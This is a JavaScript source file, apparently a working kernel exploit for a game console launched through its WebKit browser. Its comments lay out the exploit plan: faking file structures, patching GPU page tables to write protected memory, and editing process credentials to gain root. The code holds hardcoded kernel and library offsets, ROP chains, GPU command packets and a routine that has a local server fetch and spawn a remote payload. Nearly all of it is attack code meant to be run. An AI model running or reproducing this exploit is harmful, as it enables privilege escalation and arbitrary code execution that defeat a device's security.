// probe722 — probe721 with unique slot flags in bits8-15 (preserves low byte 0x7b FREAD/FWRITE).
// Fixes failed fake-file ioctl/fchmod for slots whose index low bits cleared FREAD/FWRITE.
// Keeps c2 tail fallback, B1 dual donor free, vmid 8KB leaf GPU direct write + fallback.
// probe722 — probe720 + use c2 (P2) tail page as fake-file page when c1 tail absent.
// Both donors freed in R9; c2 tails often present when c1 misses. If c2 tail chosen,
// page24 bytes come from c2, GPU write destination is P2+p24pg*SZ; tableB remains c2.
// probe722 — probe719 without pitch40 over-provision (ROP_TOO_LONG fix); keeps B1 dual
// donor free in R9, unique per-slot fake flags + slot recovery, and probe718 8KB vmid leaf GPU write.
// probe722 — probe718 + mja00 stability fixes: free BOTH donors (P and P2) in R9 before
// R10-R14 growth; over-provision tableB candidate fds (pitch40) with unique per-slot fake
// flags so any cand in 44-slot run identifies exact slot0 hitFd; guard range. Plus probe718
// vmid 8KB leaf GPU direct write + fallback. Rounds=90.
// probe722 — patch actual 8KB GPU leaf entry (fixed vmid structure): gbase PTB table has
// 64KB-leaf region at +0 (32 entries) and 8KB-leaf region at +0x800 (256 entries). For a
// faulted 4KB/8KB page, 64KB entry is a marker pointer (0x0900...005) to the 8KB slice;
// actual leaf is at table+0x800+((VA>>13)&0xff)*8 with PA mask 0xfffffff000. Patch that
// leaf's PA to S physical frame (S page 8KB aligned), GPU copy P1410_SRC -> P1410_COPY
// (VA +0x14000, 8KB aligned) writes real LOAD2 page; restore leaf; verify. Fallback remap.
// probe722 — GPU vmid 64KB leaf patch (corrected): put P1410_COPY in a separate 64KB GPU chunk
// (P1410_SRC + 0x14000, VA offset 0x4000) so source chunk P1410_SRC stays intact; vmid leaf index
// is bits16-20 (64KB leaves, PA mask 0x0000ffffff0000, not 4KB PTE index). Walk vmid table to
// leaf-table entry, patch leaf PA to S 64KB chunk base (0x...40000; VA offset0x4000 hits S page),
// GPU DMA copy 0x1000 modified S page P1410_SRC -> P1410_COPY writes physical S page; restore leaf;
// verify static S reads match. Fallback probe714 PTE-remap. Rounds=90.
// probe722 — patch process GPU vmid-table leaf for P1410_COPY to S physical frame, then GPU copy.
// From probe715: CPU PTE edit did not affect GPU translation; GPU uses per-vmid table
// (gbase_map_2; vmspace+0x1ec -> vmid; record 0xffffffff83dea570+slide+vmid*0x100, root VA +0x38).
// Walk vmid table via arbitrary kernel reads (levels bits39-47,30-38,21-29,12-20), log entries,
// patch leaf PFN to S physical frame preserving flags, GPU DMA copy 0x1000 S page -> P1410_COPY,
// restore vmid leaf, read S via original static slots. If S flags changed => true physical write.
// Else fallback probe714 PTE-remap path. Rounds=90.
// probe722 — test direct GPU physical write to protected LOAD2 security_flags page.
// From probe714: after copying S page to stage, instead of immediately remapping S PTE,
// map P1410_COPY PTE (same flags incl GPU bits, RW) to S physical frame; use GPU DMA copy
// 0x1000 from P1410_SRC (modified S page at offset0) to P1410_COPY; restore copy PTE; read S
// via original static slots. If flags changed -> actual physical page written (GPU bypasses
// NPT), no S PTE remap needed. If not changed, fall back to probe714 remap_write path.
// probe722 — PTE-remap write of security_flags without touching protected LOAD2 page.
// From probe713: testwrite direct-map fchown on harmless user page passed; actual dmapAlias
// write to S crashed (physical LOAD2 page protected). New plan:
//  - extra page P1410_COPY (=P1410_SRC+0x4000, outside 0x4000 GPU source range) mapped.
//  - read P1410_COPY PTE via dynamic slot; remap its PTE to S physical frame (user readable),
//    flush via mprotect, copy whole S 4KB page to stage q.sPage, restore PTE+prot.
//  - modify copy in stage (newSF/newT/newQA/newUt), write to P1410_COPY, remap S's PTE to
//    P1410_COPY physical frame, thrash TLB (32MB /dev/zero read), verify S via static slots.
//  - verify phase restores tableB, cleanup. P1410_COPY page must stay mapped while Guide alive.
// probe722 — incremental direct-map write validation. Walks S, alias, ptePage, and testVA
// (P1410_SRC+0x3f00 user page) mappings; logs flags. Round testwrite: updates slots40/39
// f_data to testAlias, GPU-writes page24, fchown(hit+40,0x11223344,0x55667788), reads via
// hit+39 expecting 0x11223344. If testOk, phase write does actual flags via dmapAlias;
// then verify static S slots, restore tableB/root checks, cleanup. Rounds72.
const P1410_ROUNDS = 280;
globalThis.POC_ROUNDS = P1410_ROUNDS;

const P1410_MAGIC = 0x1122334455667788n;
const P1410_ELF_LEN = 394568;
const P1410_SYMS = {
  __error: [0, 0xf890],
  close: [0, 0x27650],
  execve: [0, 0x1cc80],
  free: [1, 0x4ef0],
  getpid: [0, 0x1ba50],
  kevent: [0, 0x1b4b0],
  kill: [0, 0x1beb0],
  kqueue: [0, 0x1d2d0],
  malloc: [1, 0x4ee0],
  memcpy: [1, 0x3e80],
  memset: [1, 0x14850],
  open: [0, 0x27a30],
  printf: [1, 0x14720],
  puts: [1, 0x43250],
  realloc: [1, 0x4f10],
  recv: [0, 0x8310],
  rfork_thread: [0, 0x1bce0],
  sceKernelSendNotificationRequest: [0, 0x49a0],
  strcmp: [1, 0x42930],
  strerror: [1, 0x7b5a0],
  strlen: [1, 0x4800],
  sysctl: [0, 0x7a0],
  vsnprintf: [1, 0x5fb60],
  waitpid: [0, 0x28270],
};
const P1410_JX_SIZE = 0x60000;
const P1410_IMG_SIZE = 0x60000;
const P1410_STEP = 0xC000;
const P1410_COPY_ROUNDS = P1410_IMG_SIZE / P1410_STEP; // 8 rounds, 4 stage buffers each
const P1410_LOOP_SUM = 500500n;
const P1410_RET_HOME = 0x484f4d45n;
const P1410_RELOC_VAL = 0x12345679n;

globalThis.POC_QUIET = true;

const P1410_P = 0x600D00000;
const P1410_P2 = 0x601200000;
const P1410_DST = 0x600010000;
const P1410_CMD = 0x600000000;
const P1410_SRC = 0x601700000;
const P1410_PAGES = 256;
const P1410_SZ = 0x4000;
const P1410_COPY = P1410_SRC + 0x14000; // page in next 64KB GPU chunk, offset 0x4000
const P1410_SRC_LEN = 0x15000; // covers SRC 0x4000 + gap + P1410_COPY page
const P1410_BIG_VA = 0x602000000;
const P1410_BIG_LEN = 0x2000000;
const P1410_VPLEN = P1410_PAGES * P1410_SZ; // 0x400000
const P1410_DST_LEN = 3 * P1410_VPLEN; // 0xC00000
const P1410_PROT_R = 1;
const P1410_PROT_W = 2;
const P1410_PROT_GPU_R = 0x10;
const P1410_PROT_GPU_W = 0x20;
const P1410_MAP_PRIVATE = 0x2;
const P1410_MAP_FIXED = 0x10;
const P1410_MAP_ANON = 0x1000;
const P1410_SHMT = 0x202;
const P1410_SHMBIG = 0x200000;
const P1410_GC_SUBMIT = 0xc0108102;
const P1410_PAT = 0x4141414141414141n;
const P1410_PRE_TOTAL = 4000;
const P1410_POST_TOTAL = 4220;
const P1410_TOTAL_DUPS = P1410_PRE_TOTAL + P1410_POST_TOTAL; // 8220
const P1410_CLOSE_PER_ROUND = 690;
const P1410_FAKE_FLAGS = 0x1234567b;
const P1410_RUNLEN = 44;
const P1410_PROBE_PITCH = 40;
const P1410_FAKE_REFCOUNT = 0x10;
const P1410_FAKE_OFF = 0x100;
const P1410_FAKE_OFF2 = 0x200;
const P1410_FAKE_OFF3 = 0x300;
const P1410_FAKE_OFF4 = 0x400;
const P1410_FAKE_OFF5 = 0x500;
const P1410_FAKE_OFF6 = 0x600;
const P1410_FAKE_OFF7 = 0x700;
const P1410_FAKE_OFF8 = 0x800;
const P1410_FAKE_OFF9 = 0xa00;
const P1410_FAKE_OFF10 = 0xb00;
const P1410_WRITE32_OFF = 0x900;
const P1410_FAKE_OFF11 = 0xc00;
const P1410_FAKE_OFF12 = 0xd00;
const P1410_FAKE_OFF13 = 0xe00;
const P1410_FAKE_OFF14 = 0xf00;
const P1410_FAKE_OFF15 = 0x1000;
const P1410_FAKE_OFF16 = 0x1100;
const P1410_FAKE_OPS = 0x1200;
const P1410_FAKE_OFF17 = 0x1300;
const P1410_FAKE_OFF18 = 0x1400;
const P1410_FAKE_OFF19 = 0x1500;
const P1410_FAKE_OFF20 = 0x1600;
const P1410_FAKE_OFF21 = 0x1700;
const P1410_FAKE_OFF22 = 0x1800;
const P1410_SCRATCH_OFF = 0x1f00;
const P1410_WRITE_OFF = 0x80;
const P1410_WRITE_MODE = 0x1ab;
const P1410_SIG = { STACK_CHK: 0xffffffff83b5c310n, RET1: 0xffffffff80d08650n, RET2: 0xffffffff809e3db7n, LOCKCLS: 0xffffffff8277d910n };
const P1410_SHMOPS = 0xffffffff8277fc98n;
const P1410_MNT_PATH = '/user/system/webkit/webbrowser/p1410m';
const P1410_MP4_PATH = '/user/system/webkit/webbrowser/p1410m/mp4/dump';
const P1410_DEVSTAT_PATH = '/user/system/webkit/webbrowser/p1410m/devstat';
const P1410_DMEMCNT_PATH = '/user/system/webkit/webbrowser/p1410m/dmem/cnt0';
const P1410_DECID_PATH = '/user/system/webkit/webbrowser/p1410m/decid';
const P1410_MP4DECID_PATH = '/user/system/webkit/webbrowser/p1410m/mp4/dump_for_decid';

let p1410 = {};
function p1410StageBufs(q, off) {
  const bufs = [q.srcBuf, q.pat, q.pm4, q.pm4P2];
  const lens = [0x4000, 0x4000, 0x2000, 0x2000];
  const rels = [0, 0x4000, 0x8000, 0xa000];
  for (let i = 0; i < 4; i++) {
    const so = off + rels[i];
    const len = Math.min(lens[i], P1410_IMG_SIZE - so);
    if (len > 0) write_buffer(bufs[i], q.jxImg.subarray(so, so + len));
  }
}

function p1410M(n) {
  const p = malloc(n);
  for (let i = 0; i < n; i++) write8(p + i, 0);
  return p;
}
function p1410Str(s) {
  const p = p1410M(s.length + 1);
  for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
  write8(p + s.length, 0);
  return p;
}
function p1410Sync(tag, data) { try { send_beacon_sync(tag, data); } catch (e) {} }

// Optional Tester-mode handoff (same as probe757): the Tester server injects
// HEN_AUTOLOAD_URL into index.html. After a successful probe, ask local
// socksrv (TCP 9021) to fetch that URL over HTTP and spawn it; no inbound
// connection to the console is needed.
let p1410HenAutoloadStarted = false;
function p1410HenAutoload() {
  const url = globalThis.HEN_AUTOLOAD_URL;
  if (!url || p1410HenAutoloadStarted) return;
  p1410HenAutoloadStarted = true;
  const target = 'http://127.0.0.1:9021/?uri=' + encodeURIComponent(url) + '&t=' + Date.now();
  let tries = 0;
  function report(data) {
    try { if (typeof send_beacon_sync === 'function') send_beacon_sync('HEN_PULL', data); } catch (e) {}
  }
  function attempt() {
    tries++;
    let settled = false;
    try {
      const xhr = new XMLHttpRequest();
      xhr.open('GET', target, true);
      xhr.timeout = 20000;
      xhr.onload = function () {
        if (settled) return; settled = true;
        const txt = String(xhr.responseText || '');
        report(`tries=${tries}|status=${xhr.status}|len=${txt.length}|done=${txt.indexOf('boot step: done') >= 0 ? 1 : 0}|welcome=${txt.indexOf('welcome to AniketosHEN') >= 0 ? 1 : 0}`);
      };
      xhr.onerror = function () {
        if (settled) return; settled = true;
        if (tries < 20) setTimeout(attempt, 600);
        else report(`tries=${tries}|status=error`);
      };
      xhr.ontimeout = function () {
        if (settled) return; settled = true;
        const txt = String(xhr.responseText || '');
        report(`tries=${tries}|status=timeout|len=${txt.length}|done=${txt.indexOf('boot step: done') >= 0 ? 1 : 0}`);
      };
      xhr.send();
    } catch (e) {
      if (tries < 20) setTimeout(attempt, 600);
      else report(`tries=${tries}|status=exception`);
    }
  }
  setTimeout(attempt, 1200);
}
function p1410U32(bytes, off) {
  return (bytes[off] | (bytes[off + 1] << 8) | (bytes[off + 2] << 16) | (bytes[off + 3] << 24)) >>> 0;
}
function p1410U64(bytes, off) {
  let x = 0n;
  for (let i = 7; i >= 0; i--) x = (x << 8n) | BigInt(bytes[off + i] & 0xff);
  return x;
}
function p1410PutU32(bytes, off, value) {
  let x = BigInt.asUintN(32, BigInt(value));
  for (let i = 0; i < 4; i++) { bytes[off + i] = Number(x & 0xffn); x >>= 8n; }
}
function p1410PutU64(bytes, off, value) {
  let x = BigInt.asUintN(64, value);
  for (let i = 0; i < 8; i++) { bytes[off + i] = Number(x & 0xffn); x >>= 8n; }
}
function p1410BuildReadPm4(buf, srcBase, dstBase) {
  for (let i = 0; i < P1410_PAGES; i++) {
    const o = i * 0x1c;
    const src = srcBase + i * P1410_SZ;
    const dst = dstBase + i * P1410_SZ;
    write32(buf + o + 0x00, 0xc0055002);
    write32(buf + o + 0x04, 0x8c00c000);
    write32(buf + o + 0x08, src & 0xffffffff); write32(buf + o + 0x0c, Math.floor(src / 0x100000000));
    write32(buf + o + 0x10, dst & 0xffffffff); write32(buf + o + 0x14, Math.floor(dst / 0x100000000));
    write32(buf + o + 0x18, P1410_SZ);
  }
}
function p1410BuildWritePm4(buf, src, dst) {
  write32(buf + 0x00, 0xc0055002);
  write32(buf + 0x04, 0x8c00c000);
  write32(buf + 0x08, src & 0xffffffff); write32(buf + 0x0c, Math.floor(src / 0x100000000));
  write32(buf + 0x10, dst & 0xffffffff); write32(buf + 0x14, Math.floor(dst / 0x100000000));
  write32(buf + 0x18, P1410_SZ);
}
function p1410BuildCopyPm4(buf, src, dst, len) {
  write32(buf + 0x00, 0xc0055002);
  write32(buf + 0x04, 0x8c00c000);
  write32(buf + 0x08, src & 0xffffffff); write32(buf + 0x0c, Math.floor(src / 0x100000000));
  write32(buf + 0x10, dst & 0xffffffff); write32(buf + 0x14, Math.floor(dst / 0x100000000));
  write32(buf + 0x18, len);
}
function p1410DupRaw(t, fd, count) {
  const arr = [];
  for (let i = 0; i < count; i++) arr.push(t.pop_rax, 41, t.pop_rdi, fd, t.syscall_wrapper);
  return arr;
}
function p1410Scan(addr, pages) {
  const res = {pat:0, zero:0, kptr:0, other:0, pages:'', cap4k:[], cap8k:[], cap16k:[], tails:[], ptrs:[]};
  let b;
  try { b = read_buffer(addr, pages * P1410_SZ); } catch (e) { res.err = String(e); return res; }
  let ps = [];
  for (let pg = 0; pg < pages; pg++) {
    const base = pg * P1410_SZ;
    let pp = 0, pz = 0, pk = 0, po = 0;
    let tail8 = null;
    const cap = p1410U32(b, base);
    if (cap === 0x1000) res.cap4k.push(pg);
    if (cap === 0x2000) res.cap8k.push(pg);
    if (cap === 0x4000) res.cap16k.push(pg);
    for (let oo = 0; oo < P1410_SZ; oo += 8) {
      const x = p1410U64(b, base + oo);
      if (x === P1410_PAT) pp++;
      else if (x === 0n) pz++;
      else if (x >= 0x800000000n) { pk++; res.kptr++; }
      else { po++; res.other++; }
      if (x !== 0n && (x & 0x3fffn) === 0n && x >= 0xffff800000000000n && x < 0xffffffff00000000n) {
        if (res.ptrs.length < 20) res.ptrs.push(`p${pg}+0x${oo.toString(16)}=0x${x.toString(16)}`);
        if (oo === 8) tail8 = x;
      }
    }
    if (tail8 !== null && pz >= 2040 && tail8 >= 0xffffff8000000000n && tail8 < 0xffffffc000000000n && res.tails.length < 10) res.tails.push({pg, off:8, val:tail8.toString(16), big:tail8, zero:pz});
    res.pat += pp; res.zero += pz;
    let tag = '.';
    if (pp === P1410_SZ / 8) tag = 'A';
    else if (pz === P1410_SZ / 8) tag = 'Z';
    else if (pk > 0) tag = 'K';
    else if (po > 0) tag = 'O';
    ps.push(tag);
  }
  res.pages = ps.join('');
  res.b = b;
  return res;
}

function p1410FindTablePage(c2, q) {
  const PAY0 = 0x20007ffffffffffn, PAY1 = 0x4000000001fffffn;
  let best = null;
  for (let pg = 0; pg < P1410_PAGES; pg++) {
    const base = pg * P1410_SZ;
    let phase = -1;
    for (let off = 0; off + 0x18 <= 0x2000; off += 8) {
      if (p1410U64(c2.b, base + off + 8) === PAY0 && p1410U64(c2.b, base + off + 0x10) === PAY1) { phase = off % 0x30; break; }
    }
    if (phase < 0) continue;
    const counts = new Map(); let total = 0;
    for (let off = phase; off + 0x30 <= P1410_SZ; off += 0x30) {
      const q8 = p1410U64(c2.b, base + off + 8), q10 = p1410U64(c2.b, base + off + 0x10), fp = p1410U64(c2.b, base + off);
      if (q8 === PAY0 && q10 === PAY1 && fp > 0x1000n && fp < 0xffffffffffffffffn) {
        const key = fp.toString();
        counts.set(key, (counts.get(key) || 0) + 1); total++;
      }
    }
    if (total < 30) continue;
    let bestfp = '0', bestcount = 0;
    for (const [k, v] of counts) if (v > bestcount) { bestfp = k; bestcount = v; }
    if (bestcount < 30) continue;
    let s = -1;
    for (let off = phase; off + 0x30 <= P1410_SZ; off += 0x30) {
      const q8 = p1410U64(c2.b, base + off + 8), q10 = p1410U64(c2.b, base + off + 0x10), fp = p1410U64(c2.b, base + off);
      if (q8 === PAY0 && q10 === PAY1 && fp.toString() === bestfp) { s = off; break; }
    }
    if (s < 0) continue;
    const cands = [];
    const seen = new Set();
    const pushFd = (fd) => {
      if (fd >= q.firstDup && fd <= q.lastDup && fd < 16384 && !seen.has(fd)) { seen.add(fd); cands.push(fd); }
    };
    for (let k = 0; k < 49; k++) {
      const num = k * 0x4000 + s - 8;
      if (num >= 0 && (num % 0x30) === 0) pushFd(num / 0x30);
    }
    if (cands.length === 0) continue;
    const cand = { pg, s, fp: bestfp, count: bestcount, total, cands };
    if (!best || cand.count > best.count) best = cand;
  }
  return best;
}

function p1410FindSlide(buf, len) {
  const known = [P1410_SIG.STACK_CHK, P1410_SIG.RET1, P1410_SIG.RET2, P1410_SIG.LOCKCLS];
  const counts = new Map();
  const samples = [];
  const n = Math.min(len, 0x400);
  for (let off = 0; off + 8 <= n; off += 8) {
    const x = p1410U64(buf, off);
    if (x >= 0xffffffff80000000n && x < 0xffffffffffffffffn) {
      if (samples.length < 12) samples.push(`0x${off.toString(16)}=0x${x.toString(16)}`);
      for (const u of known) {
        if (x > u) {
          const d = x - u;
          if (d > 0n && d < 0x80000000n) {
            const key = d.toString();
            counts.set(key, (counts.get(key) || 0) + 1);
          }
        }
      }
    }
  }
  let best = 0n, bestc = 0;
  for (const [k, v] of counts) {
    if (v > bestc) { bestc = v; best = BigInt(k); }
  }
  return { slide: best, count: bestc, samples };
}

function poc_prepare() {
  const q = {};
  q.gcPath = p1410Str('/dev/gc');
  q.zeroPath = p1410Str('/dev/zero');
  q.pat = p1410M(P1410_SZ);
  for (let o = 0; o < P1410_SZ; o += 8) write64(q.pat + o, P1410_PAT);
  q.srcBuf = p1410M(P1410_SZ);
  q.sPage = p1410M(0x1000);
  q.pm4GW = p1410M(0x40);
  q.pm4 = p1410M(0x2000);
  q.pm4P2 = p1410M(0x2000);
  q.pm4W24 = p1410M(0x40);
  q.pm4WB = p1410M(0x40);
  q.pm4R = p1410M(0x40);
  q.msg = p1410M(0x200);
  q.reply = p1410M(0x400);
  q.opt = p1410M(0x10);
  q.ts = p1410M(0x10);
  q.out1 = p1410M(0x10);
  q.out2 = p1410M(0x10);
  q.out3 = p1410M(0x10);
  q.out4 = p1410M(0x10);
  q.out5 = p1410M(0x10);
  q.out6 = p1410M(0x10);
  q.out7 = p1410M(0x10);
  q.out8 = p1410M(0x10);
  q.out9 = p1410M(0x10);
  q.out10 = p1410M(0x10);
  q.out11 = p1410M(0x10);
  q.drOut = p1410M(0x100);
  for (let i = 0; i < 0x100; i++) write8(q.drOut + i, 0);
  q.authBuf = p1410M(0x88 * 5);
  for (let i = 0; i < 0x88 * 5; i++) write8(q.authBuf + i, 0);
  p1410 = q;
  p1410BuildReadPm4(q.pm4, P1410_P, P1410_DST);
  p1410BuildReadPm4(q.pm4P2, P1410_P2, P1410_DST + 2 * P1410_VPLEN);
  p1410BuildCopyPm4(q.pm4GW, P1410_SRC, P1410_COPY, 0x1000);
  for (let i = 0; i < 0x200; i++) write8(q.msg + i, 0xaa);
  for (let i = 0; i < 0x98; i++) write8(q.msg + i, 0);
  write32(q.opt, 5);
  write64(q.ts, 0n); write64(q.ts + 8, 10000000n);
  write16(q.msg + 0, 0x1f0);
  write8(q.msg + 2, 5);
  write8(q.msg + 3, 4);
  write32(q.msg + 12, 0x41);
  write32(q.msg + 20, 0x1234);
  write8(q.msg + 0x98, 0x58);
  write8(q.msg + 0x99, 2);
  write32(q.msg + 0x9c, 0x0100007f);
  write8(q.msg + 0xf0, 0xff);
  write8(q.msg + 0xf1, 28);
  for (let k = 0; k < 14; k++) write64(q.msg + 0xf8 + k * 8, 0xdead00000000n + BigInt(k));
  q.sleep50 = p1410M(16); write64(q.sleep50, 0n); write64(q.sleep50 + 8, 50000000n);
  q.sv = p1410M(8);
  q.submitBuf = p1410M(0x10);
  q.ibRec = p1410M(0x10);
  q.submitBufW = p1410M(0x10);
  q.ibRecW = p1410M(0x10);
  write32(q.ibRec + 0, 0xc0023f00);
  write32(q.ibRec + 4, P1410_CMD & 0xffffffff);
  write32(q.ibRec + 8, Math.floor(P1410_CMD / 0x100000000));
  write32(q.ibRec + 12, P1410_PAGES * 7);
  write32(q.submitBuf + 0, 0);
  write32(q.submitBuf + 4, 1);
  write64(q.submitBuf + 8, BigInt(q.ibRec));
  write32(q.ibRecW + 0, 0xc0023f00);
  write32(q.ibRecW + 4, P1410_CMD & 0xffffffff);
  write32(q.ibRecW + 8, Math.floor(P1410_CMD / 0x100000000));
  write32(q.ibRecW + 12, 7);
  write32(q.submitBufW + 0, 0);
  write32(q.submitBufW + 4, 1);
  write64(q.submitBufW + 8, BigInt(q.ibRecW));
  q.gcFd = -1; q.shmFd = -1; q.shm2Fd = -1; q.xferFd = -1; q.sv0 = -1; q.sv1 = -1; q.zeroFd = -1; q.rtmFd = -1;
  q.firstDup = -1; q.lastDup = -1; q.preEndFd = -1;
  q.stop = false; q.leak = 'n/a'; q.leakCand = [];
  q.exploitReady = false; q.p24pg = -1; q.p24FromC2 = false; q.tbBpg = -1; q.tbOff = -1; q.tbFp = '0'; q.tbCount = 0; q.candFds = []; q.hitFd = -1; q.fakeK = 0n; q.wantFake = -1; q.kBase = 0n; q.slide = 0n; q.slideCount = 0; q.readSafe = false; q.expRead = -1;
  q.pageBOrig = null; q.pageBMod = null; q.origFp = 0n; q.origFp2 = 0n; q.fakeK2 = 0n; q.wrTarget = 0n; q.expWrite = 0; q.wrPair = false; q.fchmodRet = -1; q.wrGot = -1; q.writeOk = false; q.twentyTwo = false; q.cred = 0n; q.credLo = -1; q.credHi = -1; q.credOk = false; q.credRef = -1; q.credUid = -1; q.credRuid = -1; q.credSvuid = -1; q.credGid = -1; q.rootOk = false; q.seteuidRet = -1; q.uid1v = -1; q.euid1v = -1; q.setuidRet = -1; q.setgidRet = -1; q.uid2v = -1; q.euid2v = -1; q.gid2v = -1; q.egid2v = -1; q.credFchmodRet = -1; q.gidFchmodRet = -1; q.gid1v = -1; q.egid1v = -1; q.uidR = -1; q.euidR = -1; q.gidR = -1; q.egidR = -1; q.uidR2 = -1; q.euidR2 = -1; q.gidR2 = -1; q.egidR2 = -1; q.twentyTwo = false; q.wr32 = 0n; q.fchownRet = -1; q.fchownZeroRet = -1; q.w0 = -1; q.w1 = -1; q.wz0 = -1; q.wz1 = -1; q.wOk = false; q.wzOk = false; q.crossVal = -1; q.capsLo = -1; q.capsHi = -1; q.preCred = -1; q.cross67 = -1; q.fakeOps = 0n; q.fchmodAltRet = -1; q.capHiAfter = -1; q.fchmodUidRet = -1; q.fchmodCapRet = -1; q.seteuidBackRet = -1; q.uidC = -1; q.euidC = -1; q.capSet = false; q.twentyTwo = false; q.altUidRet = -1; q.svuid48Ret = -1; q.cap62Ret = -1; q.capHiSet = -1; q.origFlag = -1; q.origCnt = -1; q.flagPre = -1; q.cntPre = -1; q.fl0 = -1; q.fchownFlagRet = -1; q.flagPost = -1; q.cntPost = -1; q.fl1 = -1; q.restoreRet = -1; q.flag2 = -1; q.cnt2 = -1; q.fl2 = -1; q.restoredOk = false; q.newFoLow = -1; q.origFoLow = -1; q.origFoHigh = -1; q.foLow0 = -1; q.foHigh0 = -1; q.fchownChmodRet = -1; q.foLow1 = -1; q.foHigh1 = -1; q.fchmodGlobalRet = -1; q.scr0 = -1; q.chmodOk = false; q.restLo = -1; q.restHi = -1; q.newFilePtr = 0n; q.openNewRet = -1; q.closeQRet = -1; q.newFpOk = false; q.actCred = 0n; q.actLo = -1; q.actHi = -1; q.actOk = false; q.rdUid0 = -1; q.rdRuid0 = -1; q.setUidRet = -1; q.rdUid1 = -1; q.rdRuid1 = -1; q.uidA = -1; q.euidA = -1; q.restoreUidRet = -1; q.rdUid2 = -1; q.uidB = -1; q.euidB = -1; q.credEditOk = false; q.auth0 = 0n; q.auth1 = 0n; q.auth2 = 0n; q.auth3 = 0n; q.auth4 = 0n; q.caps0 = 0n; q.caps3 = 0n; q.caps4 = 0n; q.appBefore = -1; q.appAfter07 = -1; q.appRcmgr = -1; q.appRestored = -1; q.setAuth07Ret = -1; q.setAuthRcmgrRet = -1; q.setCapsRet = -1; q.restoreAuthRet = -1; q.restoreCapsRet = -1; q.credForgeOk = false; q.mntPath = 0; q.fstypePath = 0; q.fstypeKey = 0; q.fspathKey = 0; q.iov = 0; q.mp4Path = 0; q.devstatPath = 0; q.dmemcntPath = 0; q.decidPath = 0; q.mp4decidPath = 0; q.nmountRet = -1; q.dmemcntA = -1; q.mkdirRet = -1; q.mountRet = -1; q.mp4A = -1; q.mp4B = -1; q.devstatA = -1; q.devstatB = -1; q.decidC = -1; q.mp4decidC = -1; q.mountErrno = -1;
  q.closeEnabled = false; q.cleanupCur = 0; q.cleanupEnd = -1;
  q.cleanupStartUsed = 0; q.cleanupN = 0;
  q.restoreIdx = 0; q.prevCred = 0n;
  q.jitDone = false; q.liveCred = 0n; q.liveCredOk = false; q.jitC1Lo = 0; q.jitC1Hi = 0; q.jitA80 = 0; q.jitA84 = 0; q.jitA88 = 0; q.jitA82raw = 0; q.jitReadOk = false; q.jitBitsOk = false; q.jxStep = ''; q.jxExecFd = -1; q.jxWriteFd = -1; q.jxRxAddr = 0; q.jxRwAddr = 0; q.jxWrote = false; q.jxCopied = false; q.jxOk = false; q.jxEax = 0; q.jxChunksOk = 0; q.jxOff = 0; q.jxImageOk = false; q.jxEntryOk = false; q.bssEndOk = false; q.rbExp0 = 0; q.rbExp1 = 0; q.rbExp2 = 0; q.rbExp3 = 0; q.rxWr = 0;
  q.liveCredLo = -1; q.liveCredHi = -1; q.jitC1Lo = -1; q.jitC1Hi = -1; q.jitA80 = -1; q.jitA84 = -1; q.jitA88 = -1; q.jitA82raw = -1; q.jitReadOk = false;
  q.jitC1LoBack = -1; q.jitC1HiBack = -1; q.jitA82Back = -1; q.jitW1 = -1; q.jitW2 = -1; q.jitBitsOk = false;
  q.jxStep = 'idle'; q.jxExecFd = -1; q.jxWriteFd = -1; q.jxRxAddr = -1; q.jxRwAddr = -1; q.jxEax = -2; q.jxOk = false; q.jxWrote = false; q.jxCopied = false;
  q.jxMem = 0n; q.jxMemOk = false; q.jxRet = 0n; q.jxRetOk = false; q.jxPidOk = false; q.jxFunc = 0; q.notifyPtr = 0; q.notifyPrep = false; q.jxNotifyOk = false;
  q.ctxPtr = 0; q.ctxPrep = false; q.jxEntry = 0; q.jxSumOk = false;
  q.elfOk = false; q.elfMagic = 0; q.elfEntry = 0; q.elfPhnum = 0; q.elfPfilesz = 0; q.elfLoads = 0; q.elfRela = 0; q.elfSym = 0; q.elfUnresolved = 0; q.elfOther = 0; q.jxRelocOk = false; q.jxErrnoOk = false; q.elfType = 0;
  q.jxImg = null; q.jxOff = 0; q.jxTrunc = -1; q.jxChunksOk = 0; q.elfSrc = ''; q.elfLen = 0; q.elfErr = '';
  q.rbExp0 = 0n; q.rbExp1 = 0n; q.rbExp2 = 0n; q.rbExp3 = 0n; q.jxImageOk = false; q.bssEndOk = false;
  q.entryArg = 0; q.entryOut = -999; q.jxEntryCalled = false; q.jxEntryOk = false;
  q.stubAddr = 0; q.stubEax = -2; q.stubRet = 0n; q.stubOk = false; q.rxWr = -999;
  q.dlRet = 0; q.dlRaw = 0n; q.dlOut = 0n; q.dlOk = false;
  q.kpStep = ''; q.kpVerRet = -999; q.kpVerPtr = 0n; q.kpVerRaw = []; q.kpMaster = -1; q.kpVictim = -1; q.kpPipe0 = -1; q.kpPipe1 = -1; q.kpSrc = null; q.kpRd = [0n,0n,0n,0n]; q.kpWr = []; q.kpPFd = 0n; q.kpFdFiles = 0n; q.kpFdeM = 0n; q.kpFdeV = 0n; q.kpFileM = 0n; q.kpFileV = 0n; q.kpPcbM = 0n; q.kpPcbV = 0n; q.kpInpM = 0n; q.kpInpV = 0n; q.kpFdeP = 0n; q.kpCntM8 = 0n; q.kpCntV8 = 0n; q.kpFileP = 0n; q.kpTcOld8 = 0n; q.kpPipeFile = 0n; q.kpKdata = 0n;
  q.resOk = false; q.resMode = ''; q.resErr = ''; q.resCount = 0; q.resKBase = 0; q.resCBase = 0; q.resAligned = false; q.resNotifyMatch = false; q.resStrerrorMatch = false; q.jxMallocOk = false; q.jxStrlenOk = false;
  q.pid = 0; q.phase = 'init'; q.lastPhase = ''; q.slotOffs = []; q.dbgS = 0n;
  q.dmapBase = 0n; q.pidHash = 0n; q.pidMask = 0n; q.dmap1 = 0; q.dmap2 = 0;
  q.bucketAddr = 0n; q.curProc = 0n; q.procTries = 0; q.vmspace = 0n; q.pmap = 0n; q.pml4 = 0n;
  q.pml4e = 0n; q.pdpte = 0n; q.pde = 0n; q.pte = 0n; q.physByte = 0n; q.dmapAlias = 0n;
  q.idx = { pml4: 0, pdpt: 0, pd: 0, pt: 0 };
  q.walkStep = 'idle'; q.dynAddr = 0n; q.pageOk = false; q.aliasOk = false;
  q.flagsPre = []; q.flagsNew = []; q.flagsPost = []; q.writeRet = []; q.verifyOk = false; q.dbgRootFinal = false;
  q.lastPostRaw = [];
  q.walkLabel = ''; q.walkVA = 0n; q.pteSAddr = 0n; q.pteSVal = 0n; q.pteSLevel = 0;
  q.aliasLeafVal = 0n; q.aliasLeafAddr = 0n; q.aliasLeafLevel = 0; q.aliasLeafPhys = 0n;
